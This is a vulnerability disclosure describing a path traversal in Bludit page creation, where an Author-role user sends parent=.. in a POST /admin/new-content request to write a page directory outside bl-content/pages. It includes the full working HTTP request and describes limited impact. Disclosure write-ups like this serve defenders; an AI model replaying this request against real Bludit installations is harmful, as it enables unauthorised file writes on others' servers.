# bludit-page-parent-path-traversal-arbitrary-file-write


## Summary

Bludit through 3.22.0, and 4.0.0-alpha-1, has a path traversal vulnerability in page creation. When an administrator has disabled Extreme Friendly URL (extremeFriendly=false), Text::cleanUrl() in bl-kernel/helpers/text.class.php keeps "." and "/" characters, so an authenticated user with the Author role can set parent=.. in a POST /admin/new-content request to create a page whose key is "../<slug>". Bludit then creates a directory and writes the page's index.txt one level above the bl-content/pages/ directory, inside bl-content/. The write is bounded to a new directory one level up with a fixed filename and text content, so there is no file overwrite and no code execution.

## Disclosure & Acknowledgment

A security advisory reporting this vulnerability was sent to the Bludit developers on November 11, 2026, following the project's [Security Policy](https://github.com/bludit/bludit/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image14.png)


## Walkthrough

> Endpoint: POST /admin/new-content

> Preconditions: logged in as author; Settings -> SEO -> Extreme friendly URL = disabled (extremeFriendly=false).

![Image 1](evidence/image1.png)

Disable Allow Unicode under EXTREME FRIENDLY URL

![Image 2](evidence/image2.png)

```
POST /admin/new-content HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 438
Origin: http://127.0.0.1:8090
Connection: keep-alive
Referer: http://127.0.0.1:8090/admin/new-content
Cookie: BLUDIT-KEY=3f25214cc6ecb0f1ab5b322978b31fb8
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i

tokenCSRF=8ed22ce1210efd280764395704124f98bf1b4e51c2b6705cfe0e7f5159a6726792f6377cf2dd5469368c14f2b685ed02492300006f11c92940daa26d236518e6&uuid=1a892a69a01884edfa95ac9e147a51ab&type=published&coverImage=&content=%3Cp%3Etraversaltest%3C%2Fp%3E&category=&description=&date=2026-11-11+13%3A18%3A32&typeSelector=published&position=4&tags=&template=&externalCoverImage=&slug=pwned&noindex=0&nofollow=0&noarchive=0&title=pathtraversal&parent=..
```

![Image 3](evidence/image3.png)

the default directory is :  /var/www/bludit/bl-content/pages


![Image 4](evidence/image4.png)

If we list : /var/www/bludit/bl-content/

![Image 5](evidence/image5.png)

we can find that the path was traversed.

![Image 6](evidence/image6.png)
